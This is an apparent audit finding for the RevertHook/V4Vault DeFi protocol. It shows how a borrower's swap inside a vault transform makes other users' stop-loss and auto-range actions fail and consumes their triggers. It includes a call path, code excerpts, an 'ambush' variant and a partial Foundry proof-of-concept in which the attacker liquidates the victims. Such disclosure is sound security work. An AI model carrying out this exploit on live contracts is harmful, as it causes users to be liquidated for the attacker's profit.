# Swap inside a vault transform fails crossed auto-mode actions of vault positions and consumes their triggers

## Summary
RevertHook runs every trigger-driven action of a vault position (AUTO_EXIT, AUTO_RANGE and AUTO_LEVERAGE) as a nested `vault.transform`, and the triggers that fired it are already consumed before that transform runs: AUTO_EXIT and AUTO_RANGE remove all of the position's triggers, and AUTO_LEVERAGE loses the crossed trigger, which `_afterSwap` has already popped from the list. `V4Vault.transform` allows only one transform at a time: while `transformedTokenId` is non-zero, any further `transform` reverts with `Reentrancy`. Any vault borrower can open a transform on their own position with an allowlisted transformer such as `V4Utils` and swap on a RevertHook pool from inside it. The swap moves the price across other users' triggers, and the hook runs their actions while the vault is still locked by the borrower's transform. Every nested `vault.transform` reverts, the hook swallows the revert and only emits `HookActionFailed`, and the consumed triggers are never restored. The victims' configs still show their auto modes, but no trigger is left in the direction the price moved that could ever fire them. When the market then keeps moving the same way, the victims' stop-losses and deleverage steps do not run, their loans become unhealthy and they are liquidated with a penalty, while the swapper can be the liquidator who collects that penalty.

## Root Cause
The hook consumes a vault position's triggers before it knows whether the vault can run the action at all, and the vault rejects every transform while another transform on any of its positions is open. Each of the two pieces is intended on its own, and the team accepts that a failed action is not re-armed (`AUDIT-ACCEPTED-HOOK-TRIGGER-CONSUME`). What breaks the assumption behind that acceptance is that the failure can be forced by anyone: the vault lock is held by an unrelated borrower, and that borrower decides when a swap crosses the victims' triggers while the lock is held.

The call path from the borrower's own transform to the victim's lost trigger is:

```
V4Vault.transform(attackerTokenId, V4Utils)          // transformedTokenId = attackerTokenId
 → V4Utils.execute → _executeWithdrawAndSwap
   → Swapper._routerSwap → UniversalRouter.execute   // swap on the victims' RevertHook pool
     → PoolManager.swap → RevertHook.afterSwap → _afterSwap
       → popTokenIds(tick)                           // victim tokenIds popped from the trigger list
       → _dispatchAutomationAction → _handleAutoExit / _handleAutoRange / _handleAutoLeverage
         → _removePositionTriggersWithConfig         // EXIT / RANGE: all victim triggers removed
         → _transformViaVault                        // EXIT / RANGE via _executePositionAction
           → try V4Vault.transform(victimTokenId, hook)
             → transformedTokenId != 0 → revert Reentrancy
           ← catch {} → success = false
         → emit HookActionFailed                     // triggers stay consumed, config unchanged
```

A borrower who has a position in the vault opens a transform on it with an allowlisted transformer. `V4Vault.transform` marks the vault as busy before it calls the transformer and clears the mark only after the transformer returns:

[`V4Vault.sol::transform` L679-L705](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/vault/V4Vault.sol#L679-L705):
```solidity
if (transformedTokenId != 0) {
    revert Reentrancy();
}
transformedTokenId = tokenId;
...
(bool success,) = transformer.call(data);
if (!success) {
    revert TransformFailed();
}
```

With `WITHDRAW_AND_COLLECT_AND_SWAP`, `V4Utils` removes the borrower's liquidity and swaps it through the router. The amount, the swap data and therefore the pool and direction of the swap are all chosen by the caller:

[`V4Utils.sol::_executeWithdrawAndSwap` L511-L520](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/vault/transformers/V4Utils.sol#L511-L520):
```solidity
if (!(poolKey.currency0 == targetToken)) {
    (uint256 amountInDelta, uint256 amountOutDelta) = _routerSwap(
        Swapper.RouterSwapParams(
            poolKey.currency0,
            targetToken,
            instructions.amountIn0,
            instructions.amountOut0Min,
            instructions.swapData0
        )
    );
```

[`Swapper.sol::_routerSwap` L100-L109](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/shared/swap/Swapper.sol#L100-L109):
```solidity
if (isUniversalRouter) {
    // Handle Universal Router case
    (, bytes memory routerData) = abi.decode(params.swapData, (address, bytes));
    UniversalRouterData memory data = abi.decode(routerData, (UniversalRouterData));
    if (!params.tokenIn.isAddressZero()) {
        params.tokenIn.transfer(universalRouter, params.amountIn);
    }
    IUniversalRouter(universalRouter)
    .execute{value: params.tokenIn.isAddressZero() ? params.amountIn : 0}(
```

The swap reaches the hook's `_afterSwap` with the router as `caller`, so the early return for the hook's own swaps does not apply. The walk pops the tokenIds stored at each crossed trigger tick from the list and dispatches their actions one by one:

[`RevertHookCallbacks.sol::_afterSwap` L161-L181](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/hook/RevertHookCallbacks.sol#L161-L181):
```solidity
(uint256[] memory tokenIdsAtTick, bool tickDrained) =
    list.popTokenIds(tick, _MAX_EXECUTIONS_PER_SWAP - executedActions);
...
for (uint256 i; i < length;) {
    PositionConfig storage config = _positionConfigs[tokenIdsAtTick[i]];
    _dispatchAutomationAction(
        key,
        tokenIdsAtTick[i],
        config.modeFlags,
        increasing,
        tick,
        config.autoExitIsRelative,
        config.autoExitTickLower,
        config.autoExitTickUpper
    );
```

For AUTO_EXIT (and the same way for AUTO_RANGE in `_handleAutoRange`), the handler first removes every trigger the position has, on both sides, and only then runs the action. For a position whose owner is a vault, `_executePositionAction` goes to `_transformViaVault`:

[`RevertHookExecution.sol::_handleAutoExit` L96-L108](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/hook/RevertHookExecution.sol#L96-L108):
```solidity
// @custom:accepted-risk AUDIT-ACCEPTED-HOOK-TRIGGER-CONSUME
// Triggers are consumed before action execution. Failed actions emit recovery
// events rather than automatically re-arming the fired trigger.
_removePositionTriggersWithConfig(tokenId, poolKey, _positionConfigs[tokenId]);

if (!_executePositionAction(
        owner,
        tokenId,
        abi.encodeCall(this.autoExit, (poolKey, tokenId, isUpperTrigger)),
        abi.encodeCall(positionActions.autoExit, (poolKey, tokenId, isUpperTrigger))
    )) {
    _emitActionFailed(tokenId, Mode.AUTO_EXIT);
}
```

AUTO_LEVERAGE, reached directly or through `_handleAutoRangeOrLeverage` when the leverage trigger is the nearer one, does not call `_removePositionTriggersWithConfig`, but the crossed trigger is already gone: `popTokenIds` removed the tokenId from that tick before dispatch. The handler goes straight to `_transformViaVault` and, on failure, only sets a flag. New triggers around a new base tick are added only at the end of a successful `autoLeverage`, so after a failure the base tick stays where it was and nothing replaces the popped trigger. The trigger on the other side is still in the list, but it points the other way. Because `autoLeverage` decreases leverage whenever the debt ratio is above target, the trigger lost when the price moves against the position is exactly the one that would have repaid debt:

[`RevertHookExecution.sol::_handleAutoLeverage` L151-L162](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/hook/RevertHookExecution.sol#L151-L162):
```solidity
function _handleAutoLeverage(PoolKey memory poolKey, uint256 tokenId, bool isUpperTrigger) internal override {
    // Skip a position whose NFT no longer exists so a dead trigger cannot revert the swap (H-2).
    (address owner, bool exists) = _tryGetOwner(tokenId, false);
    if (!exists || !_vaults[owner]) {
        return;
    }

    if (!_transformViaVault(owner, tokenId, abi.encodeCall(this.autoLeverage, (poolKey, tokenId, isUpperTrigger))))
    {
        autoLeverageNeedsAttention[tokenId] = true;
        _emitActionFailed(tokenId, Mode.AUTO_LEVERAGE);
    }
}
```

In all three modes `_transformViaVault` calls `vault.transform` for the victim's token. The vault is still inside the borrower's transform, so `transformedTokenId` is the borrower's token and the call reverts with `Reentrancy` at its very first check. The revert is caught and turned into `false`:

[`RevertHookExecution.sol::_transformViaVault` L271-L277](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/hook/RevertHookExecution.sol#L271-L277):
```solidity
function _transformViaVault(address vault, uint256 tokenId, bytes memory data) internal returns (bool success) {
    _setHookTransformToken(tokenId);
    try IVault(vault).transform(tokenId, address(this), data) {
        success = true;
    } catch {}
    _setHookTransformToken(0);
}
```

Nothing in this path checks whether the vault is free before the triggers are removed, and nothing puts them back after the vault refuses. The victim's position is untouched, its debt is unchanged, its config keeps its mode flags, and its triggers are gone: from both lists for AUTO_EXIT and AUTO_RANGE, and on the crossed side for AUTO_LEVERAGE. The only on-chain trace is `autoLeverageNeedsAttention`, which nothing in the hook reads to re-arm the position. The borrower's own transform then finishes normally, because the vault only checks the health of the borrower's position.

## Attack Path
There are two ways to hold the vault lock while the victims' triggers are crossed. In the first, the attacker strikes on demand. In the second, the attacker sets a trap in advance and lets the market spring it.

In the active path the attacker only needs a small position of their own in the vault, with or without debt and without any automation. They call `vault.transform` on that position with `V4Utils` and `WITHDRAW_AND_COLLECT_AND_SWAP`, and put Universal Router commands in `swapData0` that sell on the pool where the victims' stop-losses sit. The swap is not limited to the attacker's own pool, because the router commands are arbitrary; any RevertHook pool whose positions are collateral in the same vault can be targeted. The attacker sizes the swap to cross the victims' trigger ticks, which can be read from the hook's public trigger lists. Every vault position whose trigger is crossed loses its automation in this one transaction. The attacker can trade the price back afterwards, so the cost is the pool fee on both legs plus price impact, and nothing forces them to do this at a particular time: they can wait until the price is already close to the stop-loss levels, when the protection matters most.

In the ambush path the attacker uses the hook's own action as the lock holder. On a pool with native ETH, the attacker owns a vault position through a contract, enables AUTO_EXIT on it and places its trigger just ahead of the victims' triggers in the direction the market is moving. When any ordinary swap crosses the attacker's trigger, the hook runs the attacker's AUTO_EXIT through `vault.transform` on the attacker's position, and at the end it sends the leftover tokens to the position's owner. `_sendLeftoverTokens` pays native ETH with `Currency.transfer`, which forwards all remaining gas:

[`RevertHookActionBase.sol::_sendLeftoverTokens` L468-L474](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/hook/RevertHookActionBase.sol#L468-L474):
```solidity
function _sendLeftoverTokens(uint256 tokenId, Currency currency0, Currency currency1, address recipient) internal {
    uint256 amount0 = _sweepableBalance(currency0);
    uint256 amount1 = _sweepableBalance(currency1);
    if (amount0 > 0) currency0.transfer(recipient, amount0);
    if (amount1 > 0) currency1.transfer(recipient, amount1);
    emit SendLeftoverTokens(tokenId, currency0, currency1, amount0, amount1, recipient);
}
```

The attacker's contract receives control while the vault is still locked by the attacker's transform and while the PoolManager is still unlocked by the swap that fired it. From its `receive` it calls `PoolManager.swap` directly, pushes the price through the victims' triggers and settles its own delta in the same callback. Each victim action fails in the same way as in the active path. The attacker does not need to time anything: the market fires the trap, and the attacker's contract decides only how far to push. The same callback is reachable through the leftover refunds of `V4Utils` and `LeverageTransformer`, which also pay a caller-chosen recipient in native ETH from inside `vault.transform`.

The lock also fails victims without any attacker. A borrower who changes range or deleverages with `V4Utils` or `LeverageTransformer` and routes the swap through a RevertHook pool silently consumes every vault trigger that swap crosses.

## Impact Explanation
High. The victims are vault borrowers who rely on AUTO_EXIT to close the position and repay the loan before it becomes liquidatable. After the attack the stop-loss is gone while the config still shows it as active, so the borrower has no on-chain sign that they are unprotected. If the price keeps falling, the position is never exited at the stop level. It keeps losing value until it is liquidated, and the borrower loses both the drop between the stop-loss price and the liquidation price and the liquidation penalty. The attacker can be the liquidator who collects the penalty. AUTO_LEVERAGE positions lose money in the same way when the consumed trigger is on the side the price is moving against them. `autoLeverage` keeps the debt ratio at `autoLeverageTargetBps` by repaying debt each time that trigger fires. Once that trigger is gone and the base tick no longer moves, no later swap in that direction fires the position again. The ratio then drifts from the target up to the collateral factor, and the borrower is liquidated and pays the penalty, which the repeated deleverage steps would have avoided. This needs a larger move than for AUTO_EXIT, because the target ratio usually sits further from the liquidation threshold than a stop-loss does. When the consumed trigger is the one on the other side (leverage up), the borrower only misses the extra borrowing and loses nothing. The failure sets `autoLeverageNeedsAttention`, and the owner can re-arm by submitting `setPositionConfig` again (the recovery path from V4LE-71). But the owner has to notice the flag first, and an attacker who consumes the trigger when the price is already moving against the position leaves little time to do so. AUTO_RANGE positions in the vault lose their automation in the same way and stay out of range without earning fees.

The damage is not limited to one position. `_afterSwap` runs at most `_MAX_EXECUTIONS_PER_SWAP` (32) actions per swap; positions beyond that stay in the list, untouched, for the next swap. Every one of those up to 32 actions that belongs to a vault position fails; for AUTO_EXIT and AUTO_RANGE `_removePositionTriggersWithConfig` removes all triggers of each, including the upper exit if one was set, and for AUTO_LEVERAGE the crossed trigger stays popped. The cap is per swap, not per attack: the router commands of a single transform can hold several swaps, each with its own `_afterSwap` and its own 32 actions, and the attacker can repeat the transform. In practice the attacker can disable every auto-mode trigger of vault positions within reach of the price. Only positions held outside the vault are unaffected, because their actions run through a direct delegatecall instead of `vault.transform`.

The victims also keep paying for automation that no longer exists. The failure leaves the position activated, so when its fees are next collected, including the fee collection that happens inside the liquidation, the hook counts the whole time since the failure as automated time and charges the full protocol fee rate on those fees. Because a stop-loss position is usually out of range after its trigger, those fees are small; the main loss is the missed exit and the liquidation.

## Likelihood Explanation
Medium. The attack needs nothing beyond a position in the vault and an allowlisted transformer that every deployment has. It does not rely on transaction ordering, and the attacker chooses the moment. The only limit is the hook's oracle window: `_afterSwap` dispatches actions only while the pool price stays within `maxTicksFromOracle` of the oracle price, so the attacker can consume triggers only near the current oracle price. That is where the stop-losses that are about to matter sit. The victims' loss then depends on the market continuing to move past their stop-loss, which is exactly the situation a stop-loss is set up for. The same failure also happens without an attacker whenever a borrower's own transformer swap crosses vault triggers.

## Proof of Concept
userA and userB put identical positions into the vault, borrow against them and enable AUTO_EXIT at two different ticks below the range. userC puts the same position into the vault without debt and enables AUTO_RANGE. The attacker puts a small full-range position into the vault without debt or automation. `V4Utils` is an allowlisted transformer, and a small mock contract stands in for the Universal Router and swaps through the pool.

The test first runs the normal case: an ordinary user swap moves the price below all three trigger ticks, both loans are exited and repaid, userC is reminted to a new range, and after a further market fall the net worth of userA and userB is recorded. It then reverts to the state before the swap and sends the same swap from inside `vault.transform` on the attacker's position through `V4Utils`. It checks that all three actions emitted `HookActionFailed`, that the positions and debts are unchanged, that the trigger lists are empty, and that the three configs still show their modes. After the same market fall, the attacker liquidates both loans and earns the penalty, and userA and userB each end with less net worth than in the normal case.

Create a new file `test/POC_SwapInsideVaultTransformConsumesAutoExit.t.sol` and paste the code below into it:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.30;

import {Vm} from "forge-std/Vm.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {IHooks} from "@uniswap/v4-core/src/interfaces/IHooks.sol";
import {Hooks} from "@uniswap/v4-core/src/libraries/Hooks.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {PoolId, PoolIdLibrary} from "@uniswap/v4-core/src/types/PoolId.sol";
import {Currency} from "@uniswap/v4-core/src/types/Currency.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {FullMath} from "@uniswap/v4-core/src/libraries/FullMath.sol";
import {StateLibrary} from "@uniswap/v4-core/src/libraries/StateLibrary.sol";
import {LiquidityAmounts} from "@uniswap/v4-core/test/utils/LiquidityAmounts.sol";
import {Constants} from "@uniswap/v4-core/test/utils/Constants.sol";
import {Actions} from "@uniswap/v4-periphery/src/libraries/Actions.sol";
import {PositionInfo, PositionInfoLibrary} from "@uniswap/v4-periphery/src/libraries/PositionInfoLibrary.sol";
import {IWETH9} from "@uniswap/v4-periphery/src/interfaces/external/IWETH9.sol";
import {IUniswapV4Router04} from "hookmate/interfaces/router/IUniswapV4Router04.sol";

import {RevertHook} from "src/RevertHook.sol";
import {RevertHookState} from "src/hook/RevertHookState.sol";
import {PositionModeFlags} from "src/hook/lib/PositionModeFlags.sol";
import {IVault} from "src/vault/interfaces/IVault.sol";
import {V4Vault} from "src/vault/V4Vault.sol";
import {InterestRateModel} from "src/vault/InterestRateModel.sol";
import {V4Utils} from "src/vault/transformers/V4Utils.sol";
import {Swapper} from "src/shared/swap/Swapper.sol";

import {BaseTest} from "./utils/BaseTest.sol";
import {MockV4Oracle} from "./utils/MockV4Oracle.sol";

contract POC_SwapInsideVaultTransformConsumesAutoExit is BaseTest {
    using PoolIdLibrary for PoolKey;
    using PositionInfoLibrary for PositionInfo;

    // liquidity of the other LPs' full-range position
    uint128 constant OTHER_LP_FULL_RANGE_LIQUIDITY = 100e18;
    // liquidity of the other LPs' [-spacing, spacing] position
    uint128 constant OTHER_LP_NARROW_LIQUIDITY = 110e18;
    // liquidity of each of the userA, userB, userC positions
    uint128 constant USER_LIQUIDITY = 10e18;
    // liquidity of the attacker's full-range position
    uint128 constant ATTACKER_LIQUIDITY = 3e18;
    // token0 sold by the swap that crosses all trigger ticks, same amount in the normal case and the attack
    uint256 constant SWAP_AMOUNT_TOKEN0 = 2e18;
    // token0 sold by each small swap of the later market fall
    uint256 constant MARKET_DROP_STEP_TOKEN0 = 5e16;
    // tick where the later market fall stops, same in the normal case and the attack
    int24 constant MARKET_DROP_END_TICK = -640;
    // currency1 deposited into the vault by the lender
    uint256 constant LENDER_DEPOSIT = 10 ether;
    // userA and userB borrow this percent of their position value
    uint256 constant BORROW_PERCENT_OF_VALUE = 85;

    Currency currency0;
    Currency currency1;
    PoolKey poolKey;
    PoolId poolId;
    RevertHook hook;
    MockV4Oracle v4Oracle;
    V4Vault vault;
    V4Utils v4Utils;
    // stands in for the Universal Router that V4Utils calls to swap
    MockUniversalRouter universalRouter;

    address userA = makeAddr("userA");
    address userB = makeAddr("userB");
    address userC = makeAddr("userC");
    address attacker = makeAddr("attacker");

    uint256 userAId; // userA's position, in the vault with debt, AUTO_EXIT trigger tick -120
    uint256 userBId; // userB's position, in the vault with debt, AUTO_EXIT trigger tick -180
    uint256 userCId; // userC's position, in the vault without debt, AUTO_RANGE trigger tick -60 (range lower edge)
    uint256 attackerId; // attacker's position, in the vault without debt and without automation

    function setUp() public {
        // deploy PoolManager, PositionManager, routers and two tokens
        deployArtifactsAndLabel();
        (currency0, currency1) = deployCurrencyPair();
        // deploy the mock oracle
        v4Oracle = new MockV4Oracle(positionManager);
        // deploy RevertHook using the mock oracle
        _deployRevertHook();

        // create the pool with RevertHook at price 1 (tick 0)
        poolKey = PoolKey(currency0, currency1, 3000, 60, IHooks(address(hook)));
        poolId = poolKey.toId();
        poolManager.initialize(poolKey, Constants.SQRT_PRICE_1_1);
        v4Oracle.setPoolKey(Currency.unwrap(currency0), Currency.unwrap(currency1), poolKey);
        int24 spacing = poolKey.tickSpacing;
        // mint positions for other LPs: full range and [-spacing, spacing]
        _mintPositionWithLiquidity(
            TickMath.minUsableTick(spacing),
            TickMath.maxUsableTick(spacing),
            OTHER_LP_FULL_RANGE_LIQUIDITY,
            address(this)
        );
        _mintPositionWithLiquidity(-spacing, spacing, OTHER_LP_NARROW_LIQUIDITY, address(this));

        // deploy the vault lending currency1, allow the hook and set it as transformer
        vault = new V4Vault(
            "Test Lending Vault",
            "TLV",
            Currency.unwrap(currency1),
            positionManager,
            new InterestRateModel(0, 0, 0, 0),
            v4Oracle,
            IWETH9(address(0))
        );
        uint32 collateralFactor = uint32((uint256(1) << 32) * 9 / 10);
        vault.setTokenConfig(Currency.unwrap(currency0), collateralFactor, type(uint32).max);
        vault.setTokenConfig(Currency.unwrap(currency1), collateralFactor, type(uint32).max);
        vault.setLimits(0, 100 ether, 100 ether, 100 ether, 100 ether);
        vault.setHookAllowList(address(hook), true);
        vault.setTransformer(address(hook), true);
        hook.setVault(address(vault));

        // deploy V4Utils as transformer, with a mock router that swaps through the pool
        universalRouter = new MockUniversalRouter(swapRouter);
        v4Utils = new V4Utils(positionManager, address(universalRouter), address(0), permit2);
        v4Utils.setVault(address(vault));
        vault.setTransformer(address(v4Utils), true);

        // lender deposits currency1 into the vault
        IERC20(Currency.unwrap(currency1)).approve(address(vault), LENDER_DEPOSIT);
        vault.deposit(LENDER_DEPOSIT, address(this));

        // mint one position each for userA, userB, userC and the attacker
        userAId = _mintPositionWithLiquidity(-spacing, spacing, USER_LIQUIDITY, userA);
        userBId = _mintPositionWithLiquidity(-spacing, spacing, USER_LIQUIDITY, userB);
        userCId = _mintPositionWithLiquidity(-spacing, spacing, USER_LIQUIDITY, userC);
        attackerId = _mintPositionWithLiquidity(
            TickMath.minUsableTick(spacing), TickMath.maxUsableTick(spacing), ATTACKER_LIQUIDITY, attacker
        );

        // set the mock oracle position value from the pool price
        uint256 userPositionValue = _setOracleValueFromPool();

        // userA and userB put their positions in the vault, borrow, set AUTO_EXIT at -2 and -3 spacing
        uint256 borrowAmount = userPositionValue * BORROW_PERCENT_OF_VALUE / 100;
        _putInVaultBorrowAndSetConfig(userA, userAId, borrowAmount, _autoExitConfig(-2 * spacing));
        _putInVaultBorrowAndSetConfig(userB, userBId, borrowAmount, _autoExitConfig(-3 * spacing));

        // userC puts the position in the vault, no borrow, sets AUTO_RANGE
        _putInVaultBorrowAndSetConfig(userC, userCId, 0, _autoRangeConfig());

        // attacker puts the position in the vault only to be able to open vault.transform on it, no borrow, no automation
        vm.startPrank(attacker);
        IERC721(address(positionManager)).approve(address(vault), attackerId);
        vault.create(attackerId, attacker);
        vm.stopPrank();

        // give the attacker currency1 and approve the vault for the later liquidation
        deal(Currency.unwrap(currency1), attacker, 1 ether);
        vm.prank(attacker);
        IERC20(Currency.unwrap(currency1)).approve(address(vault), type(uint256).max);
    }

    function test_swapInsideTransform_consumesAutoExit_thenLiquidated() public {
        // the hook holds trigger ticks for the three positions
        (uint32 lowerTickCountBefore, uint32 upperTickCountBefore) = _getTriggerTickCounts();
        assertGt(lowerTickCountBefore + upperTickCountBefore, 0, "trigger ticks registered");
        uint256 userADebtBefore = vault.loans(userAId);
        uint256 userBDebtBefore = vault.loans(userBId);
        // save the state so the attack starts from the same point as the normal case
        uint256 stateBeforeSwap = vm.snapshotState();

        ////////////////////////////////////////////////////////////////////////////////////////////////////
        // normal case: a normal user swap crosses the three trigger ticks, then the market falls
        ////////////////////////////////////////////////////////////////////////////////////////////////////

        // a normal user sells token0 on the hooked pool and the price falls
        _swapToken0ForToken1(SWAP_AMOUNT_TOKEN0);
        // the price is now below all three trigger ticks
        _assertPriceBelowAllTriggerTicks();

        // all three actions succeed: both loans exited and repaid, userC reminted to a new range
        assertEq(vault.loans(userAId), 0, "A debt repaid");
        assertEq(vault.loans(userBId), 0, "B debt repaid");
        assertEq(positionManager.getPositionLiquidity(userAId), 0, "A closed");
        assertEq(positionManager.getPositionLiquidity(userBId), 0, "B closed");
        assertEq(positionManager.getPositionLiquidity(userCId), 0, "C moved out of the old range");

        // the market keeps falling, oracle follows the pool
        _marketDropToEndTick();

        // userA and userB net worth with a working stop-loss
        uint256 userANetWorthNormal = _netWorth(userA, userAId);
        uint256 userBNetWorthNormal = _netWorth(userB, userBId);

        ////////////////////////////////////////////////////////////////////////////////////////////////////
        // attack: the same swap, sent from inside the attacker's own vault transform, then the same market fall
        ////////////////////////////////////////////////////////////////////////////////////////////////////

        vm.revertToState(stateBeforeSwap);

        // attacker sells the same token0 amount on the hooked pool, from inside vault.transform on their own position, and the price falls
        V4Utils.Instructions memory instructions = _swapInstructions(SWAP_AMOUNT_TOKEN0);
        vm.recordLogs();
        vm.prank(attacker);
        vault.transform(attackerId, address(v4Utils), abi.encodeCall(V4Utils.execute, (attackerId, instructions)));
        Vm.Log[] memory logs = vm.getRecordedLogs();
        // the price is now below all three trigger ticks, same as in the normal case
        _assertPriceBelowAllTriggerTicks();

        // the three actions fail: each nested vault.transform reverts on the attacker's open transform
        assertTrue(_hookActionFailedEmitted(logs, userAId, RevertHookState.Mode.AUTO_EXIT), "A exit failed");
        assertTrue(_hookActionFailedEmitted(logs, userBId, RevertHookState.Mode.AUTO_EXIT), "B exit failed");
        assertTrue(_hookActionFailedEmitted(logs, userCId, RevertHookState.Mode.AUTO_RANGE), "C range failed");

        // nothing happened to the positions: liquidity and debt unchanged
        assertEq(positionManager.getPositionLiquidity(userAId), USER_LIQUIDITY, "A liquidity unchanged");
        assertEq(positionManager.getPositionLiquidity(userBId), USER_LIQUIDITY, "B liquidity unchanged");
        assertEq(positionManager.getPositionLiquidity(userCId), USER_LIQUIDITY, "C liquidity unchanged");
        assertEq(vault.loans(userAId), userADebtBefore, "A debt unchanged");
        assertEq(vault.loans(userBId), userBDebtBefore, "B debt unchanged");

        // the trigger ticks are gone while the configs still say the positions are automated
        (uint32 lowerTickCountAfter, uint32 upperTickCountAfter) = _getTriggerTickCounts();
        assertEq(lowerTickCountAfter + upperTickCountAfter, 0, "all trigger ticks consumed");
        _assertModeStillSet(userAId, PositionModeFlags.MODE_AUTO_EXIT);
        _assertModeStillSet(userBId, PositionModeFlags.MODE_AUTO_EXIT);
        _assertModeStillSet(userCId, PositionModeFlags.MODE_AUTO_RANGE);

        // the same market fall, oracle follows the pool
        _marketDropToEndTick();

        // both loans are now unhealthy and the attacker liquidates them with a penalty
        uint256 attackerNetWorthBefore = _netWorth(attacker, attackerId);
        vm.startPrank(attacker);
        vault.liquidate(_liquidateParamsToAttacker(userAId));
        vault.liquidate(_liquidateParamsToAttacker(userBId));
        vm.stopPrank();
        assertEq(vault.loans(userAId) + vault.loans(userBId), 0, "attacker paid both debts");
        assertGt(positionManager.getPositionLiquidity(userAId), 0, "A partially liquidated with a penalty");
        assertGt(_netWorth(attacker, attackerId), attackerNetWorthBefore, "attacker earns the penalty");
        uint256 userANetWorthAttack = _netWorth(userA, userAId);
        uint256 userBNetWorthAttack = _netWorth(userB, userBId);

        // userA and userB each end with less than with a working stop-loss
        assertLt(userANetWorthAttack, userANetWorthNormal, "userA ends with less than when AUTO_EXIT runs");
        assertLt(userBNetWorthAttack, userBNetWorthNormal, "userB ends with less than when AUTO_EXIT runs");
    }

    ////////////////////////////////////////////////////////////////////////////////////////////////////
    ////// helper function //////
    ////////////////////////////////////////////////////////////////////////////////////////////////////

    // deploy the full RevertHook stack at an address carrying the hook's permission flags
    function _deployRevertHook() internal {
        address flags = address(
            uint160(
                Hooks.AFTER_INITIALIZE_FLAG | Hooks.BEFORE_SWAP_FLAG | Hooks.AFTER_SWAP_FLAG
                    | Hooks.BEFORE_ADD_LIQUIDITY_FLAG | Hooks.AFTER_ADD_LIQUIDITY_FLAG
                    | Hooks.BEFORE_REMOVE_LIQUIDITY_FLAG | Hooks.AFTER_REMOVE_LIQUIDITY_FLAG
                    | Hooks.AFTER_ADD_LIQUIDITY_RETURNS_DELTA_FLAG | Hooks.AFTER_REMOVE_LIQUIDITY_RETURNS_DELTA_FLAG
            ) ^ (0x4444 << 144)
        );
        hook = deployRevertHookStack(flags, v4Oracle, makeAddr("protocolFeeRecipient")).hook;
    }

    // mint a new LP NFT to owner holding `liquidity` in [lower, upper], paid by this test contract
    function _mintPositionWithLiquidity(int24 lower, int24 upper, uint128 liquidity, address owner)
        internal
        returns (uint256 id)
    {
        bytes memory actions = abi.encodePacked(uint8(Actions.MINT_POSITION), uint8(Actions.SETTLE_PAIR));
        bytes[] memory params = new bytes[](2);
        params[0] = abi.encode(
            poolKey, lower, upper, liquidity, type(uint128).max, type(uint128).max, owner, Constants.ZERO_BYTES
        );
        params[1] = abi.encode(poolKey.currency0, poolKey.currency1);
        positionManager.modifyLiquidities(abi.encode(actions, params), block.timestamp);
        id = positionManager.nextTokenId() - 1;
    }

    // config: AUTO_EXIT when the price falls to exitTickLower, no upper exit
    function _autoExitConfig(int24 exitTickLower) internal pure returns (RevertHookState.PositionConfig memory config) {
        config.modeFlags = PositionModeFlags.MODE_AUTO_EXIT;
        config.autoExitTickLower = exitTickLower;
        config.autoExitTickUpper = type(int24).max;
        config.autoExitSwapOnLowerTrigger = true;
        config.autoExitSwapOnUpperTrigger = true;
        config.autoRangeLowerLimit = type(int24).min;
        config.autoRangeUpperLimit = type(int24).max;
    }

    // config: AUTO_RANGE when the price leaves the range, new range one spacing on each side of the price
    function _autoRangeConfig() internal view returns (RevertHookState.PositionConfig memory config) {
        config.modeFlags = PositionModeFlags.MODE_AUTO_RANGE;
        config.autoExitTickLower = type(int24).min;
        config.autoExitTickUpper = type(int24).max;
        config.autoExitSwapOnLowerTrigger = true;
        config.autoExitSwapOnUpperTrigger = true;
        config.autoRangeLowerDelta = -poolKey.tickSpacing;
        config.autoRangeUpperDelta = poolKey.tickSpacing;
    }

    // owner puts the NFT in the vault, lets the hook transform it, borrows `debt` if non-zero and sets the hook config
    function _putInVaultBorrowAndSetConfig(
        address owner,
        uint256 id,
        uint256 debt,
        RevertHookState.PositionConfig memory config
    ) internal {
        vm.startPrank(owner);
        IERC721(address(positionManager)).approve(address(vault), id);
        vault.create(id, owner);
        vault.approveTransform(id, address(hook), true);
        if (debt > 0) {
            vault.borrow(id, debt);
        }
        hook.setPositionConfig(id, config);
        vm.stopPrank();
    }

    // this test contract sells token0 for token1 on the hooked pool
    function _swapToken0ForToken1(uint256 amountIn) internal {
        swapRouter.swapExactTokensForTokens({
            amountIn: amountIn,
            amountOutMin: 0,
            zeroForOne: true,
            poolKey: poolKey,
            hookData: Constants.ZERO_BYTES,
            receiver: address(this),
            deadline: block.timestamp
        });
    }

    // V4Utils instructions: withdraw the attacker's position and sell amountIn of token0 on the hooked pool
    function _swapInstructions(uint256 amountIn) internal view returns (V4Utils.Instructions memory instructions) {
        // router input: sell token0 (zeroForOne = true) on poolKey
        Swapper.UniversalRouterData memory routerData;
        routerData.commands = hex"10";
        routerData.inputs = new bytes[](1);
        routerData.inputs[0] = abi.encode(poolKey, true);
        routerData.deadline = block.timestamp;

        // V4Utils: remove all attacker liquidity, collect, swap amountIn of token0 to currency1, send to the attacker
        instructions.whatToDo = V4Utils.WhatToDo.WITHDRAW_AND_COLLECT_AND_SWAP;
        instructions.targetToken = currency1;
        instructions.liquidity = ATTACKER_LIQUIDITY;
        instructions.amountIn0 = amountIn;
        instructions.swapData0 = abi.encode(address(universalRouter), abi.encode(routerData));
        instructions.deadline = block.timestamp;
        instructions.recipient = attacker;
        instructions.recipientNFT = attacker;
        instructions.hook = address(hook);
    }

    // market sells token0 in small steps until the pool tick reaches MARKET_DROP_END_TICK, then the oracle follows the pool
    function _marketDropToEndTick() internal {
